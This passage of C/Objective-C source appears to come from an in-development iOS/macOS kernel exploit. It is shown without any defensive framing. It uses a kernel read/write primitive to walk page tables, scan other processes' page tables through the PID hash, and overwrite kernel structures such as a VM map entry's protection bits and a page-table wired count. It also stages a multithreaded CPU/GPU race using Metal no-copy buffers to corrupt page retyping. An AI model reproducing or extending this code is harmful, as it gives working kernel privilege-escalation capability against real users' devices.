        if (c->twig_pages && (i % c->twig_pages) == 0) continue;
        volatile uint64_t *w = (volatile uint64_t *)(c->base + i * c->pg);
        uint64_t pat = atomic_load_explicit(&gFL_ReclaimPte,
                                            memory_order_acquire);
        if (pat) {
            size_t nq = c->pg / sizeof(uint64_t);
            for (size_t q = 0; q < nq; q++) w[q] = pat;
        } else {
            w[0] = 0;
        }
        n++;
        atomic_store_explicit(&c->faulted, n, memory_order_release);
    }
    atomic_store_explicit(&c->done, 1, memory_order_release);
    for (;;) __asm__ volatile("yield");
    return NULL;
}

static bool fl_krw_find_pa_fast(uint64_t va, uint64_t *paOut)
{
    uint64_t leafPa = 0, leafVa = 0, pte = 0;
    if (!fl_krw_find_leaf_table(va, NULL, &leafPa) ||
        !fl_krw_pa_alias(leafPa, &leafVa)) return false;
    uint64_t idx = (va >> 14) & 0x7ffULL;
    if (!fl_krw_rd64(leafVa + idx * 8ULL, &pte) || (pte & 3ULL) != 3ULL)
        return false;
    if (paOut) *paOut = (pte & FL_KRW_TABLE_MASK) | (va & (gPageSize - 1));
    return true;
}

static void *dbg_async_cpu_worker(void *arg)
{
    int id = (int)(intptr_t)arg;
    if (id < 0 || id >= 4) id = 0;
    if (!gFL_DebugReady || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugRWMap || !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long attempts = 0;
    int localSeq = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        attempts++;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        errno = 0;
        ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        if (wr == (ssize_t)pg)
            atomic_fetch_add_explicit(&gFL_AsyncPwriteOk, 1,
                                      memory_order_relaxed);
        // Clean the page before the GPU handshake/refault: a dirty or
        // cleaning file page makes the debug-map refault block for seconds /
        // return KERN_PROTECTION_FAILURE.
        (void)fsync(gFL_DebugFd);
        // pwrite retypes to XNU_DEFAULT; publish, let the paired GPU worker
        // pin the page, then refault to race that pin against retype.
        localSeq++;
        atomic_store_explicit(&gFL_AsyncPageSlot[id], pgidx,
                              memory_order_release);
        if (id == 0)
            atomic_store_explicit(&gFL_AsyncPage, pgidx, memory_order_release);
        atomic_store_explicit(&gFL_AsyncPubSeq[id], localSeq,
                              memory_order_release);
        uint64_t wt = fl_now_ns();
        while (atomic_load_explicit(&gFL_AsyncPinnedSeq[id],
                                    memory_order_acquire) < localSeq &&
               fl_now_ns() - wt < 100000000ULL) {
            __asm__ volatile("yield");
        }
        uint64_t unpinT0 = fl_now_ns();
        unsigned long faultRetries = 0;
        bool refaultOk = false;
        // Small retry limit: a single blocked debug fault can take seconds.
        for (unsigned long retry = 0; retry < 500; retry++) {
            sigjmp_buf jb;
            if (sigsetjmp(jb, 1) == 0) {
                fl_set_debug_jmp(&jb);
                __asm__ volatile("" ::: "memory");
                volatile uint8_t v = gFL_DebugRWMap[off];
                (void)v;
                fl_set_debug_jmp(NULL);
                refaultOk = true;
                break;
            }
            fl_set_debug_jmp(NULL);
            faultRetries++;
            atomic_fetch_add_explicit(&gFL_AsyncSigbus, 1,
                                      memory_order_relaxed);
            if (retry + 1 < 500) usleep(100);
        }
        unsigned long waitUs = (unsigned long)((fl_now_ns() - unpinT0) / 1000ULL);
        atomic_fetch_add_explicit(&gFL_AsyncUnpinRetries, faultRetries,
                                  memory_order_relaxed);
        unsigned long prevMax = atomic_load(&gFL_AsyncUnpinMaxUs);
        while (waitUs > prevMax &&
               !atomic_compare_exchange_weak(&gFL_AsyncUnpinMaxUs,
                                             &prevMax, waitUs)) {}
        if (refaultOk)
            atomic_fetch_add_explicit(&gFL_AsyncRefaultOk, 1,
                                      memory_order_relaxed);
        else
            atomic_fetch_add_explicit(&gFL_AsyncUnpinTimeouts, 1,
                                      memory_order_relaxed);
        if (!refaultOk && atomic_load(&gFL_AsyncUnpinTimeouts) <= 4)
            fl_log("v1.11 async cpu: unpin timeout id=%d page=%d retries=%lu "
                   "waitUs=%lu", id, pgidx, faultRetries, waitUs);
        atomic_fetch_add_explicit(&gFL_AsyncCpuIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *dbg_async_gpu_worker(void *arg)
{
    int wid = (int)(intptr_t)arg;
    if (wid < 0 || wid > 1) wid = 0;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugMap || !gFL_DebugBuf ||
        !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    int lastSeq = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        int seq = atomic_load_explicit(&gFL_AsyncPubSeq[wid],
                                       memory_order_acquire);
        if (seq == lastSeq || seq == 0) {
            __asm__ volatile("yield");
            continue;
        }
        lastSeq = seq;
        int pgidx = atomic_load_explicit(&gFL_AsyncPageSlot[wid],
                                         memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        unsigned long deallocsBefore = atomic_load_explicit(
            &gFL_AsyncGpuDeallocs[wid], memory_order_relaxed);
        @autoreleasepool {
            uint8_t *p = gFL_DebugMap + off;
            uint8_t saved[256];
            memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
            uint32_t origWord = 0;
            memcpy(&origWord, saved, sizeof(origWord));
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
                atomic_fetch_add_explicit(&gFL_AsyncGpuDeallocs[wid], 1,
                                          memory_order_relaxed);
            }];
            if (!b) {
                atomic_fetch_add_explicit(&gFL_AsyncPrimeFail, 1,
                                          memory_order_relaxed);
            } else {
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4
                                                  error:&err];
                if (!primeOk) {
                    unsigned long n = atomic_fetch_add_explicit(
                        &gFL_AsyncPrimeFail, 1, memory_order_relaxed) + 1;
                    if (n == 1)
                        fl_log("v1.11 async gpu: prime failed: %s",
                               err ? err.localizedDescription.UTF8String : "?");
                } else {
                    atomic_fetch_add_explicit(&gFL_AsyncPrimeOk, 1,
                                              memory_order_relaxed);
                }
                b = nil;
            }
        }
        // Wait for the MTLBuffer deallocator to actually run before waking
        // the CPU refault.
        uint64_t dT0 = fl_now_ns();
        while (atomic_load_explicit(&gFL_AsyncGpuDeallocs[wid],
                                    memory_order_relaxed) == deallocsBefore &&
               fl_now_ns() - dT0 < 50000000ULL) {
            usleep(100);
        }
        if (atomic_load_explicit(&gFL_AsyncGpuDeallocs[wid],
                                 memory_order_relaxed) == deallocsBefore) {
            static _Atomic int logged = 0;
            if (atomic_exchange_explicit(&logged, 1,
                                         memory_order_relaxed) == 0)
                fl_log("v1.11 async gpu: dealloc timeout wid=%d", wid);
        }
        atomic_store_explicit(&gFL_AsyncPinnedSeq[wid], seq,
                              memory_order_release);
        atomic_fetch_add_explicit(&gFL_AsyncGpuIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static bool fl_krw_twig_parent_leaf(uint64_t va, uint64_t *leafOut,
                                   uint64_t *parentEntryVaOut)
{
    if (!gFLKRW.papt_ready || !gFLKRW.pmap_ready) return false;
    static const unsigned shifts[2] = { 36, 25 };
    uint64_t masks[2] = {
        gFLKRW.va_bits == 42 ? 0x3fULL : 0x7ULL, 0x7ffULL
    };
    uint64_t table = gFLKRW.root_va;
    for (int level = 0; level < 2; level++) {
        uint64_t idx = (va >> shifts[level]) & masks[level];
        uint64_t entryAddr = table + idx * 8ULL;
        uint64_t entry = 0;
        if (!fl_krw_rd64(entryAddr, &entry)) return false;
        if ((entry & 3ULL) != 3ULL) return false;
        uint64_t childPa = entry & FL_KRW_TABLE_MASK;
        if (!childPa || (childPa & (gPageSize - 1))) return false;
        if (level == 1) {
            if (leafOut) *leafOut = childPa;
            if (parentEntryVaOut) *parentEntryVaOut = entryAddr;
            return true;
        }
        if (!fl_krw_pa_alias(childPa, &table)) return false;
    }
    return false;
}

struct fl_v106_watch_ctx {
    _Atomic int go;
    _Atomic int done;
    _Atomic int stop;
    uint8_t *base;
    size_t pg;
};

static void *fl_v106_watch_worker(void *arg)
{
    struct fl_v106_watch_ctx *c = (struct fl_v106_watch_ctx *)arg;
    while (!atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        if (!atomic_load_explicit(&c->go, memory_order_acquire)) {
            __asm__ volatile("yield");
            continue;
        }
        (void)mmap(c->base, c->pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        atomic_store_explicit(&c->done, 1, memory_order_release);
        while (atomic_load_explicit(&c->go, memory_order_acquire) &&
               !atomic_load_explicit(&c->stop, memory_order_relaxed)) {
            __asm__ volatile("yield");
        }
        if (atomic_load_explicit(&c->stop, memory_order_relaxed)) break;
        atomic_store_explicit(&c->done, 0, memory_order_release);
    }
    return NULL;
}

struct fl_v108_jam_ctx {
    _Atomic int stop;
    uint8_t *base;
    size_t span;
    size_t pg;
};

static void *fl_v108_jam_worker(void *arg)
{
    struct fl_v108_jam_ctx *c = (struct fl_v108_jam_ctx *)arg;
    unsigned long i = 0;
    while (!atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        (void)madvise(c->base, c->span, MADV_DONTNEED);
        for (size_t off = 0; off < c->span; off += c->pg) {
            volatile uint8_t v = c->base[off];
            (void)v;
        }
        i++;
    }
    return NULL;
}

static bool fl_v107_pidhash(uint64_t *tableOut, uint64_t *maskOut)
{
    uint64_t descAddr = 0;
    if (krw_pid_hash_descriptor(&descAddr) != KRWStatusOK || !descAddr)
        return false;
    uint64_t descriptor = 0;
    if (!fl_krw_rd64(descAddr, &descriptor)) return false;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) return false;
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0)
        return false;
    uint64_t table = fl_norm_ptr(descriptor | 0x00ff000000000000ULL);
    if (!table || (table & 7)) return false;
    *tableOut = table;
    *maskOut = mask;
    return true;
}

static bool fl_v107_proc_rootpa(uint64_t proc, uint64_t *pmapOut,
                                uint64_t *rootPaOut)
{
    uint64_t rawProcRo = 0, rawTask = 0, rawMap = 0, rawPmap = 0;
    if (!fl_krw_rd64(proc + 0x18, &rawProcRo)) return false;
    uint64_t procRo = fl_norm_ptr(rawProcRo);
    if (!procRo || !fl_krw_rd64(procRo + 0x8, &rawTask)) return false;
    uint64_t task = fl_norm_ptr(rawTask);
    if (!task || !fl_krw_rd64(task + 0x28, &rawMap)) return false;
    uint64_t map = fl_norm_ptr(rawMap);
    if (!map || !fl_krw_rd64(map + 0x58, &rawPmap)) return false;
    uint64_t pmap = fl_norm_ptr(rawPmap);
    if (!pmap) return false;
    uint64_t rootpa = 0;
    if (!fl_krw_rd64(pmap + 8, &rootpa) || !rootpa) return false;
    if (pmapOut) *pmapOut = pmap;
    if (rootPaOut) *rootPaOut = rootpa;
    return true;
}

static bool fl_v107_va_unmapped_in_self(uint64_t va)
{
    if (fl_krw_twig_parent_leaf(va, NULL, NULL)) return false;
    vm_address_t r_addr = (vm_address_t)va;
    vm_size_t r_size = 0;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t count = VM_REGION_BASIC_INFO_COUNT_64;
    mach_port_t obj = MACH_PORT_NULL;
    kern_return_t kr = vm_region_64(mach_task_self(), &r_addr, &r_size,
                                    VM_REGION_BASIC_INFO_64,
                                    (vm_region_info_t)&info, &count, &obj);
    if (obj != MACH_PORT_NULL)
        mach_port_deallocate(mach_task_self(), obj);
    if (kr == KERN_SUCCESS && r_addr <= va && va < r_addr + r_size)
        return false;
    return true;
}

struct fl_v107_cand {
    bool found;
    pid_t pid;
    uint64_t rootPa;
    uint64_t va;
    uint64_t leafPa;
    uint32_t nonempty;
    uint64_t tteVa;
    uint64_t tteRaw;
};

static void fl_v107_scan_proc(uint64_t proc, pid_t selfPid,
                              struct fl_v107_cand *best,
                              unsigned long *ptesScanned)
{
    uint32_t pid = 0;
    if (krw_kreadbuf(proc + 0x60, &pid, sizeof(pid)) != KRWStatusOK)
        return;
    if (!pid || (pid_t)pid == selfPid) return;
    uint64_t pmap = 0, rootPa = 0;
    if (!fl_v107_proc_rootpa(proc, &pmap, &rootPa)) return;
    uint64_t rootAlias = 0;
    uint64_t rootPaAl = rootPa & ~(uint64_t)(gPageSize - 1);
    if (!fl_krw_pa_alias(rootPaAl, &rootAlias)) return;
    unsigned rootMask = (gFLKRW.va_bits == 42) ? 63u : 7u;
    uint64_t rootEntries[64];
    size_t rbytes = (size_t)(rootMask + 1) * 8ULL;
    if (krw_kreadbuf(rootAlias, rootEntries, rbytes) != KRWStatusOK)
        return;
    for (unsigned i = 0; i <= rootMask; i++) {
        uint64_t rte = rootEntries[i];
        if ((rte & 3ULL) != 3ULL) continue;
        uint64_t l1pa = rte & FL_KRW_TABLE_MASK;
        if (!l1pa) continue;
        uint64_t l1alias = 0;
        if (!fl_krw_pa_alias(l1pa, &l1alias)) continue;
        uint64_t l1[2048];
        if (krw_kreadbuf(l1alias, l1, sizeof(l1)) != KRWStatusOK) continue;
        for (unsigned j = 0; j < 2048; j++) {
            uint64_t e = l1[j];
            if ((e & 3ULL) != 3ULL) continue;
            uint64_t leafPa = e & FL_KRW_TABLE_MASK;
            if (!leafPa) continue;
            uint64_t va = ((uint64_t)i << 36) | ((uint64_t)j << 25);
            if (va < 0x200000000ULL || va >= 0x7e00000000ULL) continue;
            if (!fl_v107_va_unmapped_in_self(va)) continue;
            uint64_t leafAlias = 0;
            if (!fl_krw_pa_alias(leafPa, &leafAlias)) continue;
            (*ptesScanned)++;
            uint64_t leaf[2048];
            if (krw_kreadbuf(leafAlias, leaf, sizeof(leaf)) != KRWStatusOK)
                continue;
            uint32_t nonempty = 0;
            for (unsigned k = 0; k < 2048; k++) {
                if (leaf[k] != 0) nonempty++;
            }
            if (nonempty == 0) {
                // Require the spare TTE to remain valid and unchanged for a
                // short period; otherwise it is a transient table being freed.
                uint64_t tteVa = l1alias + (uint64_t)j * 8ULL;
                usleep(3000);
                uint64_t root2 = 0, raw2 = 0, pmap2 = 0;
                bool stable = fl_v107_proc_rootpa(proc, &pmap2, &root2) &&
                              root2 == rootPa && pmap2 == pmap &&
                              fl_krw_rd64(tteVa, &raw2) && raw2 == e &&
                              ((raw2 & 3ULL) == 3ULL) &&
                              !(raw2 & 4ULL);
                if (!stable) continue;
                best->found = true;
                best->pid = (pid_t)pid;
                best->rootPa = rootPa;
                best->va = va;
                best->leafPa = leafPa;
                best->nonempty = 0;
                best->tteVa = tteVa;
                best->tteRaw = e;
                return;
            }
            if (!best->found || nonempty < best->nonempty) {
                best->found = true;
                best->pid = (pid_t)pid;
                best->rootPa = rootPa;
                best->va = va;
                best->leafPa = leafPa;
                best->nonempty = nonempty;
                best->tteVa = l1alias + (uint64_t)j * 8ULL;
                best->tteRaw = e;
            }
        }
    }
}

static bool fl_v107_find_spare_twig(pid_t selfPid, struct fl_v107_cand *best)
{
    uint64_t table = 0, mask = 0;
    if (!fl_v107_pidhash(&table, &mask)) return false;
    memset(best, 0, sizeof(*best));
    unsigned long ptesScanned = 0;
    uint64_t nbuckets = mask + 1ULL;
    if (nbuckets > 8192) nbuckets = 8192;
    for (uint64_t b = 0; b < nbuckets; b++) {
        uint64_t rawLink = 0;
        if (!fl_krw_rd64(table + b * 8ULL, &rawLink)) continue;
        for (unsigned chain = 0; chain < 16 && rawLink; chain++) {
            uint64_t link = fl_norm_ptr(rawLink);
            if (!link || (link & 7) || link < 0xa0) break;
            uint64_t proc = link - 0xa0;
            fl_v107_scan_proc(proc, selfPid, best, &ptesScanned);
            if (best->found && best->nonempty == 0) break;
            if (!fl_krw_rd64(link, &rawLink)) break;
        }
        if (best->found && best->nonempty == 0) break;
    }
    fl_log("v1.11 spare-twig scan: buckets=%llu ptesScanned=%lu "
           "found=%d pid=%d rootPa=0x%llx va=0x%llx leafPa=0x%llx nonempty=%u",
           (unsigned long long)nbuckets, ptesScanned,
           best->found ? 1 : 0, (int)best->pid,
           (unsigned long long)best->rootPa,
           (unsigned long long)best->va,
           (unsigned long long)best->leafPa, best->nonempty);
    return best->found;
}

static void fl_maptable_pivot_probe(void)
{
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gFLKRW.pmap_ready ||
        !gFLKRW.pv_head_table || !gPageSize) {
        fl_log("v1.11 PTD probe skipped krw=%d fte=%d pmap=%d pv=0x%llx pg=%zu",
               gFLKRW.active ? 1 : 0, gFLKRW.fte_ready ? 1 : 0,
               gFLKRW.pmap_ready ? 1 : 0,
               (unsigned long long)gFLKRW.pv_head_table, gPageSize);
        return;
    }
    const size_t pg = gPageSize;
    const uint64_t V = 0x5000000000ULL;
    void *r = mmap((void *)V, pg, PROT_READ | PROT_WRITE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
    if (r == MAP_FAILED) {
        fl_log("v1.11 PTD probe mmap failed errno=%d", errno);
        return;
    }
    ((volatile uint8_t *)V)[0] = 0x5a;
    uint64_t leaf = 0, parentVa = 0;
    if (!fl_krw_twig_parent_leaf(V, &leaf, &parentVa)) {
        fl_log("v1.11 PTD probe twig walk failed");
        return;
    }
    uint64_t tte0 = 0, lo = 0, hi = 0;
    (void)fl_krw_rd64(parentVa, &tte0);
    (void)fl_krw_fte_raw(leaf, &lo, &hi);
    uint64_t pai = (leaf - gFLKRW.vm_first_phys) >> 14;
    uint64_t pvh = 0;
    if (!fl_krw_rd64(gFLKRW.pv_head_table + pai * 8ULL, &pvh)) {
        fl_log("v1.11 PTD probe pvh read failed pai=0x%llx", pai);
        return;
    }
    const uint64_t PVH_HIGH_FLAGS =
        (1ULL << 62) | (1ULL << 60) | (1ULL << 58) |
        (1ULL << 55) | (1ULL << 61) | (1ULL << 54);
    uint64_t pvhType = pvh & 3ULL;
    uint64_t ptd = (pvh & ~3ULL) | PVH_HIGH_FLAGS;
    uint64_t ptdPmap = 0, ptdVa = 0, ptdInfo = 0;
    (void)fl_krw_rd64(ptd + 0, &ptdPmap);
    (void)fl_krw_rd64(ptd + 8, &ptdVa);
    (void)fl_krw_rd64(ptd + 0x10, &ptdInfo);
    uint16_t wc = 0;
    if (ptdInfo)
        (void)krw_kreadbuf(ptdInfo, &wc, 2);
    fl_log("v1.11 PTD: V=0x%llx leaf=0x%llx tte=0x%llx preType=0x%02x "
           "preLock=0x%04x pai=0x%llx pvh=0x%llx pvhType=%llu ptd=0x%llx "
           "pmap=0x%llx va=0x%llx info=0x%llx wired=%u",
           (unsigned long long)V, (unsigned long long)leaf,
           (unsigned long long)tte0, (unsigned)((lo >> 16) & 0xff),
           (unsigned)(lo & 0xffff), (unsigned long long)pai,
           (unsigned long long)pvh, (unsigned long long)pvhType,
           (unsigned long long)ptd, (unsigned long long)ptdPmap,
           (unsigned long long)ptdVa, (unsigned long long)ptdInfo,
           (unsigned)wc);
    if (pvhType != 3ULL || !ptdInfo) {
        fl_log("v1.11 PTD probe: unexpected pvh/PTD state, aborting");
        int sus = krw_suspend();
        fl_log("v1.11 carrier suspended rc=%d", sus);
        for (;;) __asm__ volatile("yield");
    }
    uint16_t one = 1;
    int wrc = krw_kwritebuf(ptdInfo, &one, 2);
    uint16_t chk = 0;
    (void)krw_kreadbuf(ptdInfo, &chk, 2);
    fl_log("v1.11 wired set rc=%d chk=%u", wrc, (unsigned)chk);
    if (wrc != KRWStatusOK) return;

    fl_stage_trace_write("stage=v1.11-unmap-wired1");
    (void)mmap((void *)V, pg, PROT_NONE,
               MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
    usleep(20000);
    uint64_t lo1 = 0, tte1 = 0;
    (void)fl_krw_fte_raw(leaf, &lo1, NULL);
    (void)fl_krw_rd64(parentVa, &tte1);
    fl_log("v1.11 after unmap wired=1: parentTte=0x%llx type=0x%02x "
           "lock=0x%04x", (unsigned long long)tte1,
           (unsigned)((lo1 >> 16) & 0xff),
           (unsigned)(lo1 & 0xffff));

    uint16_t zero = 0;
    int zrc = krw_kwritebuf(ptdInfo, &zero, 2);
    fl_log("v1.11 wired cleared rc=%d; waiting up to 12s for delayed-free poll",
           zrc);
    fl_stage_trace_write("stage=v1.11-wait-delayedfree");
    uint64_t t0 = fl_now_ns();
    int changed = 0;
    uint64_t lo2 = 0;
    while (fl_now_ns() - t0 < 12000000000ULL) {
        (void)fl_krw_fte_raw(leaf, &lo2, NULL);
        uint8_t ty = (uint8_t)((lo2 >> 16) & 0xff);
        if (ty != 0x14 && ty != 0x15) { changed = 1; break; }
        usleep(50000);
    }
    unsigned long waitedMs =
        (unsigned long)((fl_now_ns() - t0) / 1000000ULL);
    uint8_t ty2 = (uint8_t)((lo2 >> 16) & 0xff);
    fl_log("v1.11 DELAYED-FREE RESULT: changed=%d waitedMs=%lu "
           "leaf=0x%llx lo=0x%016llx type=0x%02x lock=0x%04x",
           changed, waitedMs, (unsigned long long)leaf,
           (unsigned long long)lo2, (unsigned)ty2,
           (unsigned)(lo2 & 0xffff));
    int sus = krw_suspend();
    fl_log("v1.11 carrier suspended rc=%d", sus);
    fl_stage_trace_write("stage=v1.11-ptd-delayedfree-done");
    for (;;) __asm__ volatile("yield");
}

static void *dbg_v53_retype_worker(void *arg);
static void *dbg_v53_gpu_worker(void *arg);
static void *dbg_post_retype_cpu_worker(void *arg);
static void *dbg_post_retype_gpu_worker(void *arg);

static void fl_gpu_retype_pivot_probe(void)
{
    if (!gFLKRW.active || !gFL_DebugReady || !gFL_DebugMap ||
        !gFL_DebugRWMap || !gFL_DebugPlainMap || !gFLGMMU || !gMTLDevice) {
        fl_log("v1.11 GPU/retype pivot skipped debug=%d map=%d rw=%d plain=%d "
               "gmmu=%d mtl=%d",
               gFL_DebugReady ? 1 : 0, gFL_DebugMap ? 1 : 0,
               gFL_DebugRWMap ? 1 : 0, gFL_DebugPlainMap ? 1 : 0,
               gFLGMMU ? 1 : 0, gMTLDevice ? 1 : 0);
        return;
    }
    fl_install_sigbus_recovery();
    // Make gFL_DebugMap RW in the VMA while keeping its debug flag/frame
    // type. This lets the GPU write/verify oracle work on the debug-mapped
    // pages instead of the plain alias that conflicts with debug refault.
    {
        uint64_t dmEntry = 0, dmWord = 0;
        if (fl_krw_find_map_entry((uint64_t)gFL_DebugMap, &dmEntry) &&
            fl_krw_rd64(dmEntry + 0x38, &dmWord)) {
            const int p = 4;
            uint64_t oldProt = (dmWord >> p) & 7ULL;
            if (oldProt == 5ULL) {
                uint64_t newWord = (dmWord & ~(7ULL << p)) | (3ULL << p);
                if (krw_kwritebuf(dmEntry + 0x38, &newWord, 8) == KRWStatusOK) {
                    uint64_t chk = 0;
                    (void)fl_krw_rd64(dmEntry + 0x38, &chk);
                    fl_log("v1.11 debug map prot RX->RW: entry=0x%llx "
                           "word 0x%llx->0x%llx chk=0x%llx",
                           (unsigned long long)dmEntry,
                           (unsigned long long)dmWord,
                           (unsigned long long)newWord,
                           (unsigned long long)chk);
                }
            } else {
                fl_log("v1.11 debug map prot already 0x%llx (word=0x%llx)",
                       (unsigned long long)oldProt,
                       (unsigned long long)dmWord);
            }
        }
    }
    // Read-fault every gFL_DebugMap page so GPU no-copy buffers always pin
    // a present XNU_USER_DEBUG PTE instead of returning zero on unfaulted pages.
    {
        unsigned long dmOk = 0, dmFail = 0;
        for (size_t pi = 0; pi < gFL_DebugSize / gPageSize; pi++) {
            size_t off = pi * gPageSize;
            volatile uint8_t *p = gFL_DebugMap + off;
            sigjmp_buf jb;
            if (sigsetjmp(jb, 1) == 0) {
                fl_set_debug_jmp(&jb);
                volatile uint8_t v = *p;
                (void)v;
                fl_set_debug_jmp(NULL);
                dmOk++;
            } else {
                fl_set_debug_jmp(NULL);
                dmFail++;
            }
        }
        fl_barrier();
        fl_log("v1.11 debug map read-fault: ok=%lu fail=%lu pages=%zu",
               dmOk, dmFail, gFL_DebugSize / gPageSize);
    }
    int sus = krw_suspend();
    fl_log("v1.11 GPU/retype pivot: carrier suspended rc=%d", sus);
    if (sus != KRWStatusOK) {
        fl_log("v1.11 GPU/retype pivot aborted: carrier didn't suspend");
        for (;;) __asm__ volatile("yield");
    }
    // Separate control is skipped: the async race itself reports
    // writesOk/changed/restored and avoids extra no-copy GPU buffer churn.
    fl_log("v1.11 GPU control skipped (using async race counters)");
    // The separate GPU-only control is removed: pinning a fully faulted
    // XNU_USER_DEBUG RW mapping fails all primes with OOM, and unjoined
    // control threads corrupted the phase B worker balance. The async race
    // itself reports writesOk/changed/restored and per-page unexpected reads.
    fl_log("v1.11 GPU-only control removed; running clean 2 CPU + 2 GPU race");
    fl_stage_trace_write("stage=v1.11-gpu-control-removed");

    // ---- Phase B: post-retype CPU/GPU pair with KRW FTE sampling ----
    int res = krw_resume();
    fl_log("v1.11 GPU/retype phase B: carrier resume rc=%d", res);
    if (res != KRWStatusOK) {
        fl_log("v1.11 phase B skipped: carrier resume failed");
        for (;;) __asm__ volatile("yield");
    }
    atomic_store_explicit(&gFL_Stop, 0, memory_order_release);
    atomic_store_explicit(&gFL_PostRetypeGo, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeGpuDone, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypePage, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeIters, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeRefaultOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeSigbus, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypePrimeOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypePrimeFail, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeWritesOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeChanged, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeRestored, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_PostRetypeErrLogged, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPage, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPubSeq[0], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPubSeq[1], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPinnedSeq[0], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPinnedSeq[1], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncGpuDeallocs[0], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncGpuDeallocs[1], 0, memory_order_relaxed);
    for (int si = 0; si < 4; si++)
        atomic_store_explicit(&gFL_AsyncPageSlot[si], 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncCpuIters, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPwriteOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncRefaultOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncSigbus, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncUnpinRetries, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncUnpinMaxUs, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncUnpinTimeouts, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncGpuIters, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPrimeOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncPrimeFail, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncWritesOk, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncChanged, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncRestored, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadWriteMarker, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadWriteOrig, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadWriteOther, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadRestoreOrig, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadRestoreMarker, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncReadRestoreOther, 0, memory_order_relaxed);
    atomic_store_explicit(&gFL_AsyncOtherLogs, 0, memory_order_relaxed);
    for (int oi = 0; oi < 256; oi++) {
        atomic_store_explicit(&gFL_AsyncOtherPageWrite[oi], 0,
                              memory_order_relaxed);
        atomic_store_explicit(&gFL_AsyncOtherPageRestore[oi], 0,
                              memory_order_relaxed);
    }
    atomic_store_explicit(&gFL_AsyncErrLogged, 0, memory_order_relaxed);
    pthread_t asyncTh[8];
    int ncpu = 0, ngpu = 0;
    for (int k = 0; k < 2; k++) {
        if (pthread_create(&asyncTh[ncpu + ngpu], NULL,
                           dbg_async_cpu_worker, (void *)(intptr_t)k) == 0)
            ncpu++;
    }
    for (int k = 0; k < 2; k++) {
        if (pthread_create(&asyncTh[ncpu + ngpu], NULL,
